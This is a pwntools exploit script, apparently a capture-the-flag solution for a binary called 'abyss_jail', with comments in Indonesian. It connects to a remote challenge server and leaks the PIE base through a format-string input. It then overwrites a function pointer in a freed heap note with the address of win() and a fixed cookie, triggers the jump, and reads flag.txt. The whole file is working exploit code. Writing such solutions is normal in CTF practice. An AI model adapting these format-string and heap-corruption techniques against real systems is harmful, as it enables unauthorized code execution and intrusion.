from pwn import *

# Setup
exe = './abyss_jail'
elf = context.binary = ELF(exe, checksec=False)
context.log_level = 'info'

host = '178.128.24.96'
port = 342

def start():
    if args.REMOTE:
        return remote(host, port)
    else:
        return process(exe)

io = start()

# =========================================================
#             STEP 1: LEAK PIE BASE
# =========================================================
log.info("Step 1: Leaking PIE...")
io.sendlineafter(b"nickname:\n", b".".join([b"%p"] * 20))
io.recvuntil(b"hello,\n")
leak_data = io.recvline().decode().strip().split('.')

# Mencari leak yang berakhiran 040 (offset __libc_csu_init atau main)
leaked_addr = 0
for val in leak_data:
    if val.endswith('040'):
        leaked_addr = int(val, 16)
        break

if leaked_addr == 0:
    log.error("Leak tidak ditemukan!")

# Kalkulasi Base dan Win
pie_base = leaked_addr - 0x2040 
# COBA INI: Lompat ke +4 (setelah endbr64) untuk alignment
win_func = pie_base + 0x1974 

log.success(f"PIE Base: {hex(pie_base)}")
log.success(f"Win Addr (Target): {hex(win_func)}")

# =========================================================
#             STEP 2: HEAP OVERFLOW
# =========================================================
log.info("Step 2: Triggering Overflow...")

def add_note(idx, content):
    io.sendlineafter(b"> ", b"1")
    io.sendlineafter(b"index:", str(idx).encode())
    io.sendafter(b"content:", content)

def delete_note(idx):
    io.sendlineafter(b"> ", b"3")
    io.sendlineafter(b"index:", str(idx).encode())

def edit_note(idx, content):
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b"index:", str(idx).encode())
    io.sendafter(b"new content:", content)

add_note(0, b"nakamura")
delete_note(0)

# Payload: 64 byte sampah + 8 byte alamat win + 8 byte cookie
cookie = 0x1337c0defeedbabe
payload = b"A" * 64
payload += p64(win_func)
payload += p64(cookie)

edit_note(0, payload)

# =========================================================
#             STEP 3: TRIGGER WIN
# =========================================================
log.info("Step 3: Executing win()...")
io.sendlineafter(b"> ", b"4")
io.sendlineafter(b"index:", b"0")

# Tambahkan sedikit delay agar execve punya waktu untuk jalan
io.sendline(b"cat flag.txt")
print(io.recvall())
